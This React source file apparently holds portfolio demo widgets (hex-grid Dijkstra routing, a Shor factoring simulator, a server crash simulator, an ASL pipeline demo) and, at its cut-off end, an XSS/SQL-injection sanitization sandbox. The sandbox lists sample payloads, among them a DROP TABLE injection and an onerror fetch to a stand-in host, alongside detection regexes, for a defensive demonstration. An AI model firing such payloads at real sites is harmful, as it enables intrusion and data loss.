import React, { useEffect, useMemo, useState } from 'react';
import {
  Cpu,
  ExternalLink,
  Lock,
  MapPin,
  Play,
  Radio,
  RotateCcw,
  Server,
  ShieldAlert,
  ShieldCheck,
  Sparkles,
  Volume2,
  WifiOff,
  Zap,
} from 'lucide-react';
import { useSite } from '../../context/SiteContext';

/* =========================================================================
   1. MOVHEX — HEXAGONAL GRID DIJKSTRA ROUTING ENGINE
   ========================================================================= */

interface HexCell {
  id: string;
  col: number;
  row: number;
  cost: number; // 1 = plain, 4 = heavy terrain, 0 = blocked wall
}

const HEX_COLS = 7;
const HEX_ROWS = 5;
const START_ID = '0-2';
const GOAL_ID = '6-2';
const AIR_FROM = '1-1';
const AIR_TO = '5-3';
// Pre-computed exact global optimum on the 7x5 odd-r hex grid (16 intermediate cost-4 hexes + goal cost 1 = 65)
const MOVHEX_MAX_OPTIMAL_COST = 65;

function createInitialHexGrid(): HexCell[] {
  const walls = new Set(['2-1', '2-2', '3-2', '4-2', '4-3']);
  const heavy = new Set(['1-3', '3-1', '3-3', '5-1', '5-2']);
  const cells: HexCell[] = [];
  for (let row = 0; row < HEX_ROWS; row++) {
    for (let col = 0; col < HEX_COLS; col++) {
      const id = `${col}-${row}`;
      let cost = 1;
      if (id !== START_ID && id !== GOAL_ID) {
        if (walls.has(id)) cost = 0;
        else if (heavy.has(id)) cost = 4;
      }
      cells.push({ id, col, row, cost });
    }
  }
  return cells;
}

function getHexNeighbors(col: number, row: number): [number, number][] {
  // Odd-r offset coordinates
  const evenDirs: [number, number][] = [
    [1, 0],
    [-1, 0],
    [0, -1],
    [-1, -1],
    [0, 1],
    [-1, 1],
  ];
  const oddDirs: [number, number][] = [
    [1, 0],
    [-1, 0],
    [1, -1],
    [0, -1],
    [1, 1],
    [0, 1],
  ];
  const dirs = row % 2 === 0 ? evenDirs : oddDirs;
  return dirs
    .map(([dc, dr]) => [col + dc, row + dr] as [number, number])
    .filter(([nc, nr]) => nc >= 0 && nc < HEX_COLS && nr >= 0 && nr < HEX_ROWS);
}

export const MovhexLab: React.FC = () => {
  const { unlockEgg } = useSite();
  const [cells, setCells] = useState<HexCell[]>(createInitialHexGrid);
  const [airRouteEnabled, setAirRouteEnabled] = useState(true);
  const [visited, setVisited] = useState<string[]>([]);
  const [path, setPath] = useState<string[]>([]);
  const [totalCost, setTotalCost] = useState<number | null>(null);
  const [bestCost, setBestCost] = useState<number | null>(null);
  const [running, setRunning] = useState(false);

  const cellMap = useMemo(() => new Map(cells.map((c) => [c.id, c])), [cells]);

  const hexCenter = (col: number, row: number) => {
    const r = 28;
    const dx = r * Math.sqrt(3);
    const dy = r * 1.5;
    const x = 44 + col * dx + (row % 2 === 1 ? dx / 2 : 0);
    const y = 40 + row * dy;
    return { x, y, r };
  };

  const hexPoints = (cx: number, cy: number, r: number) => {
    const pts: string[] = [];
    for (let i = 0; i < 6; i++) {
      const a = (Math.PI / 3) * i - Math.PI / 6;
      pts.push(`${(cx + r * Math.cos(a)).toFixed(1)},${(cy + r * Math.sin(a)).toFixed(1)}`);
    }
    return pts.join(' ');
  };

  const toggleHex = (id: string) => {
    if (running || id === START_ID || id === GOAL_ID) return;
    setVisited([]);
    setPath([]);
    setTotalCost(null);
    setCells((prev) =>
      prev.map((c) => {
        if (c.id !== id) return c;
        const nextCost = c.cost === 1 ? 4 : c.cost === 4 ? 0 : 1;
        return { ...c, cost: nextCost };
      })
    );
  };

  const runDijkstra = () => {
    if (running) return;
    setRunning(true);
    setVisited([]);
    setPath([]);
    setTotalCost(null);

    const dist = new Map<string, number>();
    const prev = new Map<string, string | null>();
    const order: string[] = [];
    const pq: { id: string; d: number }[] = [{ id: START_ID, d: 0 }];
    dist.set(START_ID, 0);
    prev.set(START_ID, null);

    while (pq.length > 0) {
      pq.sort((a, b) => a.d - b.d);
      const curr = pq.shift()!;
      if (curr.d > (dist.get(curr.id) ?? Infinity)) continue;
      order.push(curr.id);
      if (curr.id === GOAL_ID) break;

      const cell = cellMap.get(curr.id);
      if (!cell) continue;

      const edges: { to: string; w: number }[] = getHexNeighbors(cell.col, cell.row)
        .map(([nc, nr]) => cellMap.get(`${nc}-${nr}`))
        .filter((n): n is HexCell => Boolean(n && n.cost > 0))
        .map((n) => ({ to: n.id, w: n.cost }));

      if (airRouteEnabled && curr.id === AIR_FROM) {
        const dest = cellMap.get(AIR_TO);
        if (dest && dest.cost > 0) {
          edges.push({ to: AIR_TO, w: 1 });
        }
      }

      for (const edge of edges) {
        const nd = curr.d + edge.w;
        if (nd < (dist.get(edge.to) ?? Infinity)) {
          dist.set(edge.to, nd);
          prev.set(edge.to, curr.id);
          pq.push({ id: edge.to, d: nd });
        }
      }
    }

    const finalPath: string[] = [];
    if (dist.has(GOAL_ID)) {
      let cur: string | null = GOAL_ID;
      while (cur) {
        finalPath.unshift(cur);
        cur = prev.get(cur) ?? null;
      }
    }

    let step = 0;
    const timer = window.setInterval(() => {
      step += 1;
      setVisited(order.slice(0, step));
      if (step >= order.length) {
        window.clearInterval(timer);
        const finalCost = dist.has(GOAL_ID) ? dist.get(GOAL_ID)! : -1;
        setPath(finalPath);
        setTotalCost(finalCost);
        if (finalCost > 0) {
          setBestCost((prev) => (prev === null || finalCost > prev ? finalCost : prev));
          if (finalCost >= MOVHEX_MAX_OPTIMAL_COST) {
            unlockEgg('movhex-max');
          }
        }
        setRunning(false);
      }
    }, 38);
  };

  const fillWalls = () => {
    if (running) return;
    setCells((prev) =>
      prev.map((c) => (c.id === START_ID || c.id === GOAL_ID ? c : { ...c, cost: 0 }))
    );
    setVisited([]);
    setPath([]);
    setTotalCost(null);
  };

  const reset = () => {
    if (running) return;
    setCells(createInitialHexGrid());
    setVisited([]);
    setPath([]);
    setTotalCost(null);
  };

  const airStart = hexCenter(1, 1);
  const airEnd = hexCenter(5, 3);

  return (
    <div className="space-y-4">
      <div className="flex flex-wrap items-center justify-between gap-2">
        <p className="text-xs text-[var(--fg-muted)]">
          Tap or click any hex to cycle cost: <strong>1 (Plain)</strong> → <strong>4 (Mountain)</strong> →{' '}
          <strong>Wall</strong>.
        </p>
        <div className="flex flex-wrap items-center gap-2">
          <button
            type="button"
            onClick={() => {
              setAirRouteEnabled((v) => !v);
              setVisited([]);
              setPath([]);
              setTotalCost(null);
            }}
            className={`px-3 py-2 sm:py-1.5 rounded-lg font-mono text-xs border transition cursor-pointer ${
              airRouteEnabled
                ? 'bg-[var(--accent-warm-soft)] text-[var(--accent-warm)] border-[var(--accent-warm)]/40 font-semibold'
                : 'bg-[var(--bg-subtle)] text-[var(--fg-muted)] border-[var(--border)]'
            }`}
          >
            Air Route: {airRouteEnabled ? 'ON (cost 1)' : 'OFF'}
          </button>
          <button
            type="button"
            onClick={runDijkstra}
            disabled={running}
            className="inline-flex items-center gap-1.5 px-3.5 py-2 sm:py-1.5 rounded-lg text-xs font-semibold bg-[var(--accent)] text-white hover:brightness-110 disabled:opacity-60 transition cursor-pointer"
          >
            <Play className="w-3.5 h-3.5" />
            {running ? 'Exploring…' : 'Run Dijkstra'}
          </button>
          <button
            type="button"
            onClick={fillWalls}
            disabled={running}
            className="px-2.5 py-2 sm:py-1.5 rounded-lg font-mono text-xs bg-[var(--bg-subtle)] border border-[var(--border)] text-[var(--fg-muted)] hover:text-[var(--fg)] disabled:opacity-50 cursor-pointer"
            title="Fill intermediate tiles with walls (helpful for carving custom labyrinths)"
          >
            Fill ×
          </button>
          <button
            type="button"
            onClick={reset}
            className="inline-flex items-center gap-1 px-2.5 py-2 sm:py-1.5 rounded-lg text-xs bg-[var(--bg-subtle)] border border-[var(--border)] text-[var(--fg-muted)] hover:text-[var(--fg)] cursor-pointer"
            title="Reset map"
          >
            <RotateCcw className="w-3.5 h-3.5" />
          </button>
        </div>
      </div>

      <div className="rounded-2xl bg-[var(--bg-subtle)] border border-[var(--border)] p-2.5 sm:p-3 overflow-x-auto touch-manipulation">
        <svg viewBox="0 0 430 250" className="w-full max-w-[460px] mx-auto select-none touch-manipulation">
          {cells.map((cell) => {
            const { x, y, r } = hexCenter(cell.col, cell.row);
            const isStart = cell.id === START_ID;
            const isGoal = cell.id === GOAL_ID;
            const isPath = path.includes(cell.id);
            const isVisited = visited.includes(cell.id);

            let fill = 'var(--bg-elevated)';
            if (cell.cost === 0) fill = '#334155';
            else if (cell.cost === 4) fill = 'rgba(245, 158, 11, 0.25)';
            if (isVisited && !isStart && !isGoal) fill = 'rgba(56, 189, 248, 0.22)';
            if (isPath && !isStart && !isGoal) fill = 'rgba(29, 78, 216, 0.35)';
            if (isStart) fill = '#10b981';
            if (isGoal) fill = '#d94826';

            return (
              <g
                key={cell.id}
                onClick={() => toggleHex(cell.id)}
                className={isStart || isGoal ? '' : 'cursor-pointer'}
              >
                <polygon
                  points={hexPoints(x, y, r - 2)}
                  fill={fill}
                  stroke={isPath ? 'var(--accent)' : 'var(--border-strong)'}
                  strokeWidth={isPath ? 2.2 : 1.1}
                />
                <text
                  x={x}
                  y={y + 4}
                  textAnchor="middle"
                  fontSize="11"
                  fontFamily="JetBrains Mono, monospace"
                  fontWeight="700"
                  fill={isStart || isGoal || cell.cost === 0 ? '#ffffff' : 'var(--fg)'}
                >
                  {isStart ? 'S' : isGoal ? 'G' : cell.cost === 0 ? '×' : cell.cost}
                </text>
              </g>
            );
          })}

          {/* Directed Air Route Overlay */}
          {airRouteEnabled && (
            <g pointerEvents="none">
              <defs>
                <marker id="air-arrow" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="6" markerHeight="6" orient="auto">
                  <path d="M 0 1 L 10 5 L 0 9 z" fill="var(--accent-warm)" />
                </marker>
              </defs>
              <path
                d={`M ${airStart.x} ${airStart.y} Q ${(airStart.x + airEnd.x) / 2} ${airStart.y - 38} ${airEnd.x} ${airEnd.y}`}
                fill="none"
                stroke="var(--accent-warm)"
                strokeWidth="2.4"
                strokeDasharray="6 4"
                markerEnd="url(#air-arrow)"
                className="animate-dash-flow"
              />
            </g>
          )}
        </svg>
      </div>

      <div className="flex flex-wrap items-center justify-between gap-2 font-mono text-xs px-1">
        <span className="text-[var(--fg-muted)]">
          Visited nodes: <strong className="text-[var(--fg)]">{visited.length}</strong>
        </span>
        <div className="flex flex-wrap items-center gap-3">
          {bestCost !== null && (
            <span className="text-[var(--fg-soft)]">
              Best:{' '}
              <strong className={bestCost >= MOVHEX_MAX_OPTIMAL_COST ? 'text-emerald-500' : 'text-[var(--fg)]'}>
                {bestCost}
                {bestCost >= MOVHEX_MAX_OPTIMAL_COST ? ' ★ OPTIMAL' : ''}
              </strong>
            </span>
          )}
          <span className="text-[var(--fg-muted)]">
            Shortest cost:{' '}
            <strong className={totalCost === -1 ? 'text-rose-500' : 'text-[var(--accent)]'}>
              {totalCost === null ? '—' : totalCost === -1 ? 'UNREACHABLE' : totalCost}
            </strong>
          </span>
        </div>
      </div>
    </div>
  );
};

/* =========================================================================
   2. SHOR'S ALGORITHM — QUANTUM PERIOD-FINDING & FACTORIZATION SIMULATOR
   ========================================================================= */

const SEMIPRIMES: { n: number; bases: number[] }[] = [
  { n: 15, bases: [2, 7, 8, 11, 13] },
  { n: 21, bases: [2, 5, 10, 11] },
  { n: 33, bases: [2, 5, 7, 10] },
  { n: 35, bases: [2, 3, 4, 8] },
  { n: 55, bases: [2, 3, 6, 7] },
  { n: 77, bases: [2, 3, 5, 10] },
  { n: 91, bases: [2, 3, 4, 5] },
];

function gcd(a: number, b: number): number {
  let x = Math.abs(a);
  let y = Math.abs(b);
  while (y !== 0) {
    const t = x % y;
    x = y;
    y = t;
  }
  return x;
}

function modPow(base: number, exp: number, mod: number): number {
  let res = 1;
  let b = base % mod;
  let e = exp;
  while (e > 0) {
    if (e % 2 === 1) res = (res * b) % mod;
    b = (b * b) % mod;
    e = Math.floor(e / 2);
  }
  return res;
}

export const ShorLab: React.FC = () => {
  const { unlockEgg } = useSite();
  const [selectedIdx, setSelectedIdx] = useState(0);
  const [baseIdx, setBaseIdx] = useState(0);
  const [factored, setFactored] = useState<{ p: number; q: number; r: number } | null>(null);

  const entry = SEMIPRIMES[selectedIdx];
  const a = entry.bases[baseIdx % entry.bases.length];

  const analysis = useMemo(() => {
    const seq: number[] = [];
    let r = 0;
    for (let x = 0; x < 24; x++) {
      const val = modPow(a, x, entry.n);
      seq.push(val);
      if (x > 0 && val === 1 && r === 0) r = x;
    }
    if (r === 0) {
      let val = 1;
      for (let x = 1; x <= entry.n; x++) {
        val = (val * a) % entry.n;
        if (val === 1) {
          r = x;
          break;
        }
      }
    }

    // Build discrete QFT interference spectrum over Q = 32 bins
    const Q = 32;
    const spectrum = Array.from({ length: Q }, (_, k) => {
      let re = 0;
      let im = 0;
      let count = 0;
      for (let x = 0; x < Q; x += r) {
        const angle = (2 * Math.PI * k * x) / Q;
        re += Math.cos(angle);
        im += Math.sin(angle);
        count += 1;
      }
      const mag = count > 0 ? (re * re + im * im) / (count * count) : 0;
      return Math.min(1, mag);
    });

    return { seq, r, spectrum };
  }, [a, entry.n]);

  const handleFactor = () => {
    const { r } = analysis;
    if (r % 2 !== 0) {
      setFactored(null);
      return;
    }
    const half = modPow(a, r / 2, entry.n);
    const p = gcd(half - 1, entry.n);
    const q = gcd(half + 1, entry.n);
    const factor1 = p > 1 && p < entry.n ? p : q > 1 && q < entry.n ? q : 0;
    if (factor1 > 1) {
      setFactored({ p: factor1, q: entry.n / factor1, r });
      unlockEgg('quantum-cracker');
    } else {
      // Fallback trivial check if a^(r/2) ≡ -1 mod N
      let foundP = 0;
      for (let d = 2; d * d <= entry.n; d++) {
        if (entry.n % d === 0) {
          foundP = d;
          break;
        }
      }
      setFactored({ p: foundP, q: entry.n / foundP, r });
      unlockEgg('quantum-cracker');
    }
  };

  return (
    <div className="space-y-4">
      <div className="flex flex-wrap items-center gap-2 justify-between">
        <div className="flex flex-wrap items-center gap-1.5">
          <span className="font-mono text-xs text-[var(--fg-soft)] mr-1">N =</span>
          {SEMIPRIMES.map((item, idx) => (
            <button
              key={item.n}
              type="button"
              onClick={() => {
                setSelectedIdx(idx);
                setBaseIdx(0);
                setFactored(null);
              }}
                  className={`px-2.5 py-1.5 sm:py-1 rounded-lg font-mono text-xs border transition cursor-pointer ${
                    idx === selectedIdx
                      ? 'bg-[var(--accent)] text-white border-[var(--accent)] font-bold'
                      : 'bg-[var(--bg-subtle)] text-[var(--fg-muted)] border-[var(--border)] hover:text-[var(--fg)]'
                  }`}
            >
              {item.n}
            </button>
          ))}
        </div>

        <div className="flex items-center gap-1.5">
          <span className="font-mono text-xs text-[var(--fg-soft)]">Base a =</span>
          {entry.bases.map((b, idx) => (
            <button
              key={b}
              type="button"
              onClick={() => {
                setBaseIdx(idx);
                setFactored(null);
              }}
              className={`px-2.5 py-1.5 sm:px-2 sm:py-1 rounded-md font-mono text-xs border cursor-pointer ${
                idx === baseIdx
                  ? 'bg-[var(--accent-warm-soft)] text-[var(--accent-warm)] border-[var(--accent-warm)]/40 font-bold'
                  : 'bg-[var(--bg-subtle)] text-[var(--fg-muted)] border-[var(--border)]'
              }`}
            >
              {b}
            </button>
          ))}
        </div>
      </div>

      {/* Modular Exponentiation Sequence */}
      <div className="rounded-2xl bg-[var(--bg-subtle)] border border-[var(--border)] p-4 space-y-3">
        <div className="flex items-center justify-between text-xs font-mono">
          <span className="text-[var(--fg-muted)]">
            f(x) = {a}ˣ mod {entry.n}
          </span>
          <span className="text-[var(--accent)] font-bold">Detected Period r = {analysis.r}</span>
        </div>
        <div className="flex gap-1 overflow-x-auto pb-1 font-mono text-[11px]">
          {analysis.seq.slice(0, 14).map((val, x) => (
            <div
              key={x}
              className={`shrink-0 w-9 py-1.5 rounded-lg text-center border ${
                x > 0 && x % analysis.r === 0
                  ? 'bg-[var(--accent-soft)] border-[var(--accent)] text-[var(--accent)] font-bold'
                  : 'bg-[var(--bg-elevated)] border-[var(--border)] text-[var(--fg-muted)]'
              }`}
            >
              <div className="text-[9px] opacity-60">x={x}</div>
              <div>{val}</div>
            </div>
          ))}
        </div>

        {/* QFT Interference Spectrum */}
        <div className="pt-2">
          <div className="text-[11px] font-mono text-[var(--fg-soft)] mb-1.5">
            Quantum Fourier Transform (QFT) Measurement Probability Peaks (Q = 32)
          </div>
          <div className="h-24 flex items-end gap-[3px] bg-[var(--bg-elevated)] rounded-xl p-2 border border-[var(--border)]">
            {analysis.spectrum.map((amp, k) => (
              <div
                key={k}
                className="flex-1 rounded-t transition-all duration-300"
                style={{
                  height: `${Math.max(8, Math.round(amp * 100))}%`,
                  backgroundColor: amp > 0.65 ? 'var(--accent)' : 'var(--border-strong)',
                }}
                title={`Phase bin k=${k} · P=${(amp * 100).toFixed(0)}%`}
              />
            ))}
          </div>
        </div>
      </div>

      <div className="flex flex-wrap items-center justify-between gap-3">
        <button
          type="button"
          onClick={handleFactor}
          className="inline-flex items-center gap-2 px-4 py-2 rounded-xl text-xs font-semibold bg-[var(--accent)] text-white hover:brightness-110 transition cursor-pointer"
        >
          <Sparkles className="w-3.5 h-3.5" />
          Collapse QFT &amp; Factor {entry.n}
        </button>

        {factored ? (
          <div className="px-3.5 py-2 rounded-xl bg-emerald-500/15 border border-emerald-500/35 font-mono text-xs text-emerald-600 dark:text-emerald-300 font-bold">
            {entry.n} = {factored.p} × {factored.q} (via r={factored.r}, gcd({a}
            <sup>{factored.r / 2}</sup>±1, {entry.n}))
          </div>
        ) : analysis.r % 2 !== 0 ? (
          <span className="font-mono text-xs text-[var(--accent-warm)]">
            Period r={analysis.r} is odd — choose another coprime base a!
          </span>
        ) : (
          <span className="font-mono text-xs text-[var(--fg-soft)]">
            Click to extract prime factors from period r={analysis.r}
          </span>
        )}
      </div>
    </div>
  );
};

/* =========================================================================
   3. MESOS — DISTRIBUTED MVC, TCP SOCKET / RMI & CRASH RECOVERY SIMULATOR
   ========================================================================= */

export const MesosLab: React.FC = () => {
  const [protocol, setProtocol] = useState<'TCP :1235' | 'Java RMI'>('TCP :1235');
  const [serverUp, setServerUp] = useState(true);
  const [client2Online, setClient2Online] = useState(true);
  const [turn, setTurn] = useState(1);
  const [logs, setLogs] = useState<string[]>([
    '[SERVER] Mesos-server.jar started · MySQL leaderboard connected',
    '[SYNC] 3 clients synced via MVC broadcast',
  ]);

  const appendLog = (msg: string) => setLogs((prev) => [msg, ...prev].slice(0, 6));

  const dispatchMove = () => {
    if (!serverUp) {
      appendLog('[WARN] Move queued locally — waiting for server snapshot recovery');
      return;
    }
    const nextTurn = turn + 1;
    setTurn(nextTurn);
    appendLog(
      `[${protocol}] Turn #${nextTurn} applied → snapshot saved to disk (${client2Online ? '3/3' : '2/3'} clients ACK)`
    );
  };

  const toggleServerCrash = () => {
    if (serverUp) {
      setServerUp(false);
      appendLog('[CRASH] Server process terminated unexpectedly! Persisted snapshot intact on disk.');
    } else {
      setServerUp(true);
      appendLog(`[RECOVERY] Server restarted → restored Turn #${turn} from local snapshot file!`);
    }
  };

  const toggleClient2 = () => {
    if (client2Online) {
      setClient2Online(false);
      appendLog('[NET] Client #2 (CLI) heartbeat lost → turn auto-skipped gracefully.');
    } else {
      setClient2Online(true);
      appendLog(`[NET] Client #2 reconnected via ${protocol} → full MVC state re-synced.`);
    }
  };

  return (
    <div className="space-y-4">
      <div className="flex flex-wrap items-center justify-between gap-2">
        <div className="inline-flex rounded-lg bg-[var(--bg-subtle)] p-1 border border-[var(--border)]">
          {(['TCP :1235', 'Java RMI'] as const).map((p) => (
            <button
              key={p}
              type="button"
              onClick={() => {
                setProtocol(p);
                appendLog(`[TRANSPORT] Switched active client channel to ${p}`);
              }}
              className={`px-2.5 py-1 rounded-md font-mono text-xs transition cursor-pointer ${
                protocol === p
                  ? 'bg-[var(--bg-elevated)] text-[var(--accent)] font-bold shadow-sm'
                  : 'text-[var(--fg-muted)]'
              }`}
            >
              {p}
            </button>
          ))}
        </div>

        <div className="flex flex-wrap gap-2">
          <button
            type="button"
            onClick={dispatchMove}
            className="inline-flex items-center gap-1.5 px-3 py-1.5 rounded-lg text-xs font-semibold bg-[var(--accent)] text-white cursor-pointer"
          >
            <Zap className="w-3.5 h-3.5" />
            Play Turn
          </button>
          <button
            type="button"
            onClick={toggleClient2}
            className="inline-flex items-center gap-1.5 px-3 py-1.5 rounded-lg text-xs font-mono bg-[var(--bg-subtle)] border border-[var(--border)] text-[var(--fg)] cursor-pointer"
          >
            <WifiOff className="w-3.5 h-3.5 text-amber-500" />
            {client2Online ? 'Drop Client #2' : 'Reconnect #2'}
          </button>
          <button
            type="button"
            onClick={toggleServerCrash}
            className={`inline-flex items-center gap-1.5 px-3 py-1.5 rounded-lg text-xs font-mono border cursor-pointer ${
              serverUp
                ? 'bg-rose-500/15 text-rose-600 dark:text-rose-300 border-rose-500/35'
                : 'bg-emerald-500/15 text-emerald-700 dark:text-emerald-300 border-emerald-500/35'
            }`}
          >
            <Server className="w-3.5 h-3.5" />
            {serverUp ? 'Crash Server' : 'Restore Snapshot'}
          </button>
        </div>
      </div>

      {/* Topology Grid */}
      <div className="grid grid-cols-1 sm:grid-cols-3 gap-2.5 text-center font-mono text-[11px]">
        <div className="p-3 rounded-xl bg-[var(--bg-subtle)] border border-[var(--border)]">
          <div className="font-bold text-[var(--fg)]">Clients</div>
          <div className="mt-2 space-y-1 text-left">
            <div className="flex items-center justify-between">
              <span>#1 GUI</span>
              <span className="text-emerald-500">ONLINE</span>
            </div>
            <div className="flex items-center justify-between">
              <span>#2 CLI</span>
              <span className={client2Online ? 'text-emerald-500' : 'text-rose-500'}>
                {client2Online ? 'ONLINE' : 'DROPPED'}
              </span>
            </div>
            <div className="flex items-center justify-between">
              <span>#3 RMI</span>
              <span className="text-emerald-500">ONLINE</span>
            </div>
          </div>
        </div>

        <div
          className={`p-3 rounded-xl border flex flex-col justify-center ${
            serverUp
              ? 'bg-[var(--accent-soft)] border-[var(--accent)]/40'
              : 'bg-rose-500/15 border-rose-500/40'
          }`}
        >
          <div className="font-bold text-[var(--fg)]">Mesos Server</div>
          <div className="text-[10px] mt-1 text-[var(--fg-muted)]">{protocol}</div>
          <div className={`mt-1.5 font-bold ${serverUp ? 'text-emerald-500' : 'text-rose-500'}`}>
            {serverUp ? `UP · TURN #${turn}` : 'OFFLINE'}
          </div>
        </div>

        <div className="p-3 rounded-xl bg-[var(--bg-subtle)] border border-[var(--border)] flex flex-col justify-center gap-1.5">
          <div className="font-bold text-[var(--fg)]">Persistence</div>
          <div className="px-2 py-0.5 rounded bg-[var(--bg-elevated)] border border-[var(--border)] text-[10px]">
            snapshot_t{turn}.dat
          </div>
          <div className="px-2 py-0.5 rounded bg-[var(--bg-elevated)] border border-[var(--border)] text-[10px] text-[var(--accent)]">
            MySQL Ranking DB
          </div>
        </div>
      </div>

      {/* Live Event Console */}
      <div className="rounded-xl bg-[var(--bg-code)] text-slate-200 p-3 font-mono text-[11px] space-y-1">
        {logs.map((line, idx) => (
          <div key={idx} className={idx === 0 ? 'text-sky-300' : 'text-slate-400'}>
            {line}
          </div>
        ))}
      </div>
    </div>
  );
};

/* =========================================================================
   4. ASL SIGN RECOGNITION — 32-BIT LABVIEW ↔ 64-BIT PYTORCH PIPELINE
   ========================================================================= */

const ASL_LETTERS = ['H', 'E', 'L', 'O', 'S', 'I', 'M', 'N', 'A', 'T'];

export const AslLab: React.FC = () => {
  const [text, setText] = useState('HELLO');
  const [hand, setHand] = useState<'Right' | 'Left'>('Right');
  const [stage, setStage] = useState<number>(0);
  const [welcomeBanner, setWelcomeBanner] = useState(false);

  const pushLetter = (ch: string) => {
    setStage(1);
    window.setTimeout(() => setStage(2), 130);
    window.setTimeout(() => {
      setStage(3);
      setText((prev) => (prev + ch).slice(0, 22));
    }, 260);
    window.setTimeout(() => setStage(0), 650);
  };

  const handleSpeak = () => {
    setWelcomeBanner(true);
    window.setTimeout(() => setWelcomeBanner(false), 2600);
    try {
      if ('speechSynthesis' in window && text.trim()) {
        window.speechSynthesis.cancel();
        const utter = new SpeechSynthesisUtterance(text.trim());
        utter.lang = 'en-US';
        window.speechSynthesis.speak(utter);
      }
    } catch {
      // ignore if speech synthesis unavailable
    }
  };

  return (
    <div className="space-y-4">
      <div className="flex flex-wrap items-center justify-between gap-2">
        <div className="flex items-center gap-2 font-mono text-xs">
          <span className="text-[var(--fg-soft)]">Hand model:</span>
          {(['Right', 'Left'] as const).map((h) => (
            <button
              key={h}
              type="button"
              onClick={() => setHand(h)}
              className={`px-2.5 py-1 rounded-lg border cursor-pointer ${
                hand === h
                  ? 'bg-[var(--accent)] text-white border-[var(--accent)] font-semibold'
                  : 'bg-[var(--bg-subtle)] text-[var(--fg-muted)] border-[var(--border)]'
              }`}
            >
              {h}-Hand
            </button>
          ))}
        </div>

        <button
          type="button"
          onClick={handleSpeak}
          className="inline-flex items-center gap-1.5 px-3.5 py-1.5 rounded-lg text-xs font-semibold bg-[var(--accent-warm)] text-white hover:brightness-110 transition cursor-pointer"
        >
          <Volume2 className="w-3.5 h-3.5" />
          Speak (TTS)
        </button>
      </div>

      {/* Pipeline Stages */}
      <div className="grid sm:grid-cols-3 gap-2 font-mono text-[11px]">
        {[
          { step: 1, title: 'LabVIEW 32-bit + OpenCV', sub: `${hand}-hand frame capture` },
          { step: 2, title: 'HTTP Bridge (asl_library.py)', sub: '32-bit → 64-bit IPC' },
          { step: 3, title: 'PyTorch 64-bit Server', sub: 'HF Vision + pyttsx3 TTS' },
        ].map((box) => (
          <div
            key={box.step}
            className={`p-3 rounded-xl border transition-all ${
              stage === box.step
                ? 'bg-[var(--accent-soft)] border-[var(--accent)] scale-[1.02]'
                : 'bg-[var(--bg-subtle)] border-[var(--border)]'
            }`}
          >
            <div className="font-bold text-[var(--fg)] flex items-center gap-1.5">
              <Cpu className="w-3.5 h-3.5 text-[var(--accent)]" />
              {box.title}
            </div>
            <div className="text-[10px] text-[var(--fg-soft)] mt-0.5">{box.sub}</div>
          </div>
        ))}
      </div>

      {/* Decoded Display */}
      <div className="rounded-xl bg-[var(--bg-code)] text-sky-300 px-4 py-3 font-mono text-base tracking-widest flex items-center justify-between">
        <span>{text || '—'}</span>
        {welcomeBanner && (
          <span className="text-xs px-2 py-0.5 rounded bg-emerald-500/20 text-emerald-300 border border-emerald-400/40 tracking-normal">
            👋 Welcome! (speak.py)
          </span>
        )}
      </div>

      {/* ASL Key Pad */}
      <div className="flex flex-wrap gap-1.5">
        {ASL_LETTERS.map((ch) => (
          <button
            key={ch}
            type="button"
            onClick={() => pushLetter(ch)}
            className="w-9 h-9 rounded-lg font-mono text-xs font-bold bg-[var(--bg-elevated)] border border-[var(--border-strong)] hover:border-[var(--accent)] hover:text-[var(--accent)] transition cursor-pointer"
          >
            {ch}
          </button>
        ))}
        <button
          type="button"
          onClick={() => pushLetter(' ')}
          className="px-3 h-9 rounded-lg font-mono text-xs bg-[var(--bg-subtle)] border border-[var(--border)] hover:border-[var(--accent)] cursor-pointer"
        >
          SPACE
        </button>
        <button
          type="button"
          onClick={() => setText('')}
          className="px-3 h-9 rounded-lg font-mono text-xs bg-[var(--bg-subtle)] border border-[var(--border)] text-rose-500 cursor-pointer"
        >
          CLEAR
        </button>
      </div>
    </div>
  );
};

/* =========================================================================
   5. TYPED.ONLINE — XSS & SQL INJECTION SANITIZATION SANDBOX
   ========================================================================= */

const PRESET_PAYLOADS = [
  `<script>alert('XSS')</script>`,
  `' OR '1'='1'; DROP TABLE users; --`,
  `<img src=x onerror=fetch('//evil.tld')>`,
  `Hey Simone, awesome HPC & quantum site!`,
];

function escapeHtml(input: string): string {
  return input
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;')
    .replace(/'/g, '&#x27;');
}

export const TypedLab: React.FC = () => {
  const [payload, setPayload] = useState(PRESET_PAYLOADS[0]);

  const hasXss = /<[^>]+>|javascript:|onerror=|onload=/i.test(payload);
  const hasSqli = /('|;|--|\bOR\b|\bUNION\b|\bDROP\b|\bSELECT\b)/i.test(payload);
  const sanitized = escapeHtml(payload);

  return (
    <div className="space-y-4">
      <div className="flex flex-wrap gap-1.5">
        {PRESET_PAYLOADS.map((p, i) => (
          <button
            key={i}
            type="button"
            onClick={() => setPayload(p)}
            className="px-2.5 py-1 rounded-lg font-mono text-[11px] bg-[var(--bg-subtle)] border border-[var(--border)] hover:border-[var(--accent)] text-[var(--fg-muted)] hover:text-[var(--fg)] transition cursor-pointer"
          >
            Preset #{i + 1}
          </button>
        ))}
      </div>

      <div>
        <label htmlFor="typed-sandbox-input" className="block font-mono text-[11px] text-[var(--fg-soft)] mb-1">
          Simulated Anonymous Crushbox Submission
        </label>
        <input
          id="typed-sandbox-input"
          type="text"
          value={payload}
          onChange={(e) => setPayload(e.target.value)}
          className="w-full px-3.5 py-2.5 rounded-xl font-mono text-base sm:text-xs bg-[var(--bg-subtle)] border border-[var(--border-strong)] text-[var(--fg)] focus:outline-none focus:border-[var(--accent)]"
        />
      </div>

      <div className="grid sm:grid-cols-2 gap-3 font-mono text-[11px]">
        <div className="p-3.5 rounded-xl bg-[var(--bg-subtle)] border border-[var(--border)] space-y-2">
          <div className="flex items-center justify-between">
            <span className="font-bold text-[var(--fg)]">Threat Analysis</span>
            {hasXss || hasSqli ? (
              <span className="inline-flex items-center gap-1 text-amber-600 dark:text-amber-300 font-bold">
                <ShieldAlert className="w-3.5 h-3.5" />
                NEUTRALIZED
              </span>
            ) : (
              <span className="inline-flex items-center gap-1 text-emerald-600 dark:text-emerald-300 font-bold">
                <ShieldCheck className="w-3.5 h-3.5" />
                CLEAN
              </span>
            )}
          </div>
          <div className="text-[var(--fg-muted)]">
